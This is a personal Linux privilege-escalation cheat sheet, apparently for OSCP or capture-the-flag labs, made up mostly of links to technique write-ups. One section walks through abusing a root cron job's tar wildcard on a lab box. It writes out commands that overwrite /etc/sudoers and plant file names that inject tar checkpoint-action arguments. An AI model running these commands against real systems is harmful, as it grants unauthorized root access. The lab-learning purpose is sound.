## Get Root if user is part of LXD Linux Group
https://www.geeksforgeeks.org/tabby-hack-the-box-walkthrough-for-root-flag/?ref=rp

`git clone https://github.com/saghul/lxd-alpine-builder.git`

## CRON  backups job using TAR
The linpeas output and manual poking around releaved a backups job that gets run and saved to /home/milesdyson/backsups. The script is owned and ran as root using tar for the backups.

Reading this awsome article by int0x33 shows excatly how to abuse the wildcard in "tar * " into using file names as command arguments to be able to either run a reverse shell script or add the current user into the sudoers file.

I decided to go the sudoers route. I ran "shell" to drop into a normal shell and ran the following to have a proper tty terminals session.

python -c 'import pty;pty.spawn("/bin/bash")';
I moved to /var/www/html (which is the directory being tar'd) and ran the following.

echo 'echo "www-data ALL=(root) NOPASSWD: ALL" > /etc/sudoers' > privesc.sh
echo "/var/www/html"  > "--checkpoint-action=exec=sh privesc.sh"
echo "/var/www/html"  > --checkpoint=1
After short while I ran "sudo -l" with the following results.

User www-data may run the following commands on skynet:
    (root) NOPASSWD: ALL

## Reable Shadow
https://github.com/rabakuku/OSCP-PWK/blob/master/Priv%20Escalation/Reable%20Shadow.txt

## Writable Passwd
https://github.com/rabakuku/OSCP-PWK/blob/master/Priv%20Escalation/Writable%20Passwd.txt

## Environment Variables
https://github.com/rabakuku/OSCP-PWK/blob/master/Priv%20Escalation/Environment%20Variables.txt

## CronJobs
https://github.com/rabakuku/OSCP-PWK/blob/master/Priv%20Escalation/CronJobs.txt

## SQL Running as Root
https://github.com/rabakuku/OSCP-PWK/blob/master/Priv%20Escalation/SQL.txt

## Path Variable
https://www.hackingarticles.in/linux-privilege-escalation-using-path-variable/

## I have rooted Boxes with the following:
/bin/systemctl <-- SUID

ldx <-- Sudo: https://www.exploit-db.com/exploits/46978


## g0tmi1k

https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/

## Step by Step

https://guif.re/linuxeop#Get%20proof

## LinEnum

https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh